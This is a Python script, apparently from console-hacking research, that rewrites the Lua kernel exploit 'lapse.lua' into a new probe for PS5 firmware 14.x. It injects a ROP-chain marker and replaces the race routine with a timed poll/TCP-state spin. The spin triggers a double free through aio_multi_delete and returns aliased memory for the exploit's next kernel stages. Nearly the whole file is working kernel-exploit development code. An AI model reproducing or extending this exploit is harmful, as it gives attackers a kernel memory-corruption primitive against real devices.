"""Generate N23: lapse port v2 — suspend removed, lapse's own win
check (poll + TCP state) restored verbatim, worker marker for precise
window entry, early discriminator for the unlink-before-sleep shape.

Surgery on pristine lapse.lua (same approach as N22):
1. global worker_in_delete marker after deletion_signal alloc
2. prepare_aio_multi_delete_rop: marker write chain-step before the
   delete syscall (the marker fires the instant the worker's delete
   chain reaches the syscall, before lookup/unlink/sleep)
3. race_one: replace [suspend_chain .. return nil/end] with:
     pipe write -> spin on marker -> bounded poll+tcp spin loop with
     lapse's exact win condition -> conditional main delete ->
     deletion wait -> errs readback -> win returns aliased rthdrs,
     lose returns nil
4. NUM_RACES 12, linger 3s, bounded waits.

Discriminator shapes:
  A poll != ESRCH + tcp != EST -> main delete fires, aliased rthdrs:
     window live => continue chain (confuse/leak/arw verbatim next)
  B every poll ESRCH from iteration 1, worker completes:
     14.23 unlinks the ao from the id-table before the free/sleep =>
     double-free unreachable via this shape (hardened)
  C first non-ESRCH poll WEDGES (capture ends mid-loop, no freeze):
     poll on mid-delete id needs the holder alive-but-running =>
     retime with a single poll, not a spin

Output: probes/phase24_jail_pfs/n23_port_race2.lua
"""
import pathlib
import re

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\lapse.lua')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\n23_port_race2.lua')

lines = SRC.read_text(encoding='utf-8').splitlines()
while lines and lines[-1].strip() == '':
    lines.pop()
assert lines[-1].strip() == 'kexploit()'
lines.pop()
BODY = '\n'.join(lines)

# --- bounded waits ---
BODY = BODY.replace('    wait_for(ready_signal, 1)',
                    '    wait_for_bounded(ready_signal, 1, "ready")')
BODY = BODY.replace('    wait_for(deletion_signal, 1)',
                    '    wait_for_bounded(deletion_signal, 1, "deletion")')

# --- global marker next to the other race globals ---
OLD_G = 'deletion_signal = memory.alloc(0x8)'
assert BODY.count(OLD_G) == 1
BODY = BODY.replace(OLD_G, OLD_G + '\nworker_in_delete = memory.alloc(0x8) -- [N23] fires when the worker chain reaches the delete syscall')

# --- worker chain: marker before delete ---
OLD_DEL = '    chain:push_syscall(syscall.aio_multi_delete, request_addr, 1, sce_errs+4)'
assert BODY.count(OLD_DEL) == 1
BODY = BODY.replace(OLD_DEL,
    '    chain:push_write_qword_memory(worker_in_delete, 1) -- [N23] window-entry marker\n'
    + OLD_DEL)

# --- race_one core ---
pat = re.compile(r'    local suspend_chain = ropchain\(\)[\s\S]*?    return nil\nend')
assert len(pat.findall(BODY)) == 1
NEW_CORE = '''    -- [N23-PORT] no suspend: unblock worker, spin to its delete
    -- entry, then run lapse's own win check in a bounded spin.
    syscall.write(pipe_write_fd, pipe_buf, 1)
    local _spinok, _spinerr = pcall(function()
        while memory.read_qword(worker_in_delete):tonumber() ~= 1 do
            syscall.sched_yield()
        end
    end)
    if not _spinok then
        print("[N23] worker never reached delete entry: " .. tostring(_spinerr))
        return nil
    end
    print("[N23] worker inside delete window (chain marker fired)")

    local poll_err = memory.alloc(4)
    local poll_res = nil
    local tcp_state = nil
    local info_buf = memory.alloc(0x100)
    local iters = 0
    for _w = 1, 20000 do
        iters = _w
        if _w == 1 then print("[N23] window spin poll it.1") end
        memory.write_dword(poll_err, -1)
        local _pok = pcall(function()
            syscall.aio_multi_poll(request_addr, 1, poll_err)
        end)
        if not _pok then
            print("[N23] poll pcall failed at iteration " .. _w)
            poll_res = nil
            break
        end
        poll_res = memory.read_dword(poll_err):tonumber()
        local info_size = gsockopt(tcp_sd, IPPROTO_TCP, TCP_INFO, info_buf, 0x100)
        tcp_state = memory.read_byte(info_buf):tonumber()
        if poll_res ~= SCE_KERNEL_ERROR_ESRCH and tcp_state ~= TCPS_ESTABLISHED then
            break -- window caught
        end
        -- early close: id already unknown AND worker fully done
        if poll_res == SCE_KERNEL_ERROR_ESRCH
           and memory.read_qword(deletion_signal):tonumber() == 1 then
            break
        end
    end
    printf("[N23] spin done iters=%d poll=%s tcp=%s",
           iters, hex(poll_res or 0), hex(tcp_state or 0))

    local won_race = false
    if poll_res ~= nil and poll_res ~= SCE_KERNEL_ERROR_ESRCH
       and tcp_state ~= TCPS_ESTABLISHED then
        print("[N23] WINDOW CAUGHT — main delete firing")
        aio_multi_delete(request_addr, 1, sce_errs)
        won_race = true
    elseif poll_res == SCE_KERNEL_ERROR_ESRCH then
        print("[N23] window never opened: poll ESRCH throughout (unlink-before-sleep shape candidate)")
    end

    local _waitok, _waiterr = pcall(function()
        wait_for_bounded(deletion_signal, 1, "deletion")
    end)
    if not _waitok then
        print("[N23] deletion wait: " .. tostring(_waiterr))
        return nil
    end

    local err_main_thr = memory.read_dword(sce_errs)
    local err_worker_thr = memory.read_dword(sce_errs+4)
    printf("sce_errs: %s %s", hex(err_main_thr), hex(err_worker_thr))

    if won_race then
        if err_main_thr ~= err_worker_thr then
            error("bad won")
        end
        -- RESTORE: double freed memory has been reclaimed with harmless data
        return make_aliased_rthdrs(sds)
    end

    return nil
end'''
BODY = pat.sub(NEW_CORE, BODY)

# --- bounds ---
BODY = BODY.replace('NUM_RACES = 100', 'NUM_RACES = 12')
OLD_LINGER = 'memory.write_dword(linger_buf+4, 1) -- l_linger - how many seconds to linger for'
BODY = BODY.replace(OLD_LINGER,
    'memory.write_dword(linger_buf+4, 3) -- [N23-PORT] 3s window')

HEADER = """\
-- CRASH_CLASS: RISKY
-- PROBE N23: lapse port v2 — win check restored, suspend removed
--
-- prior art:
--   n19/n20: wedge = poll while a SUSPENDED thread holds the delete
--   n21: polls in an UNFROZEN window return cleanly
--   n22/n22c: unconditional late delete = ESRCH 12/12 (too late);
--     the poll is lapse's timing tool and N21 LICENSED it back
--
-- Blocking question this run answers:
--   does ANY poll during the worker's delete see a live id (the
--   lapse win shape), or does 14.23 unlink the id before the
--   free/sleep (hardened: double-free unreachable via this shape)?
"""

DRIVER = """


-- ============ N23 DRIVER ==================

function wait_for_bounded(addr, threshold, tag)
    local spins = 0
    while memory.read_qword(addr):tonumber() ~= threshold do
        spins = spins + 1
        if spins >= 400000000 then
            error("wait_for_bounded timeout waiting on " .. tag)
        end
    end
end

print("[N23] driver: port v2, win-check restored")
kexploit()
"""

OUT.write_text(HEADER + '\n' + BODY + DRIVER, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes)')
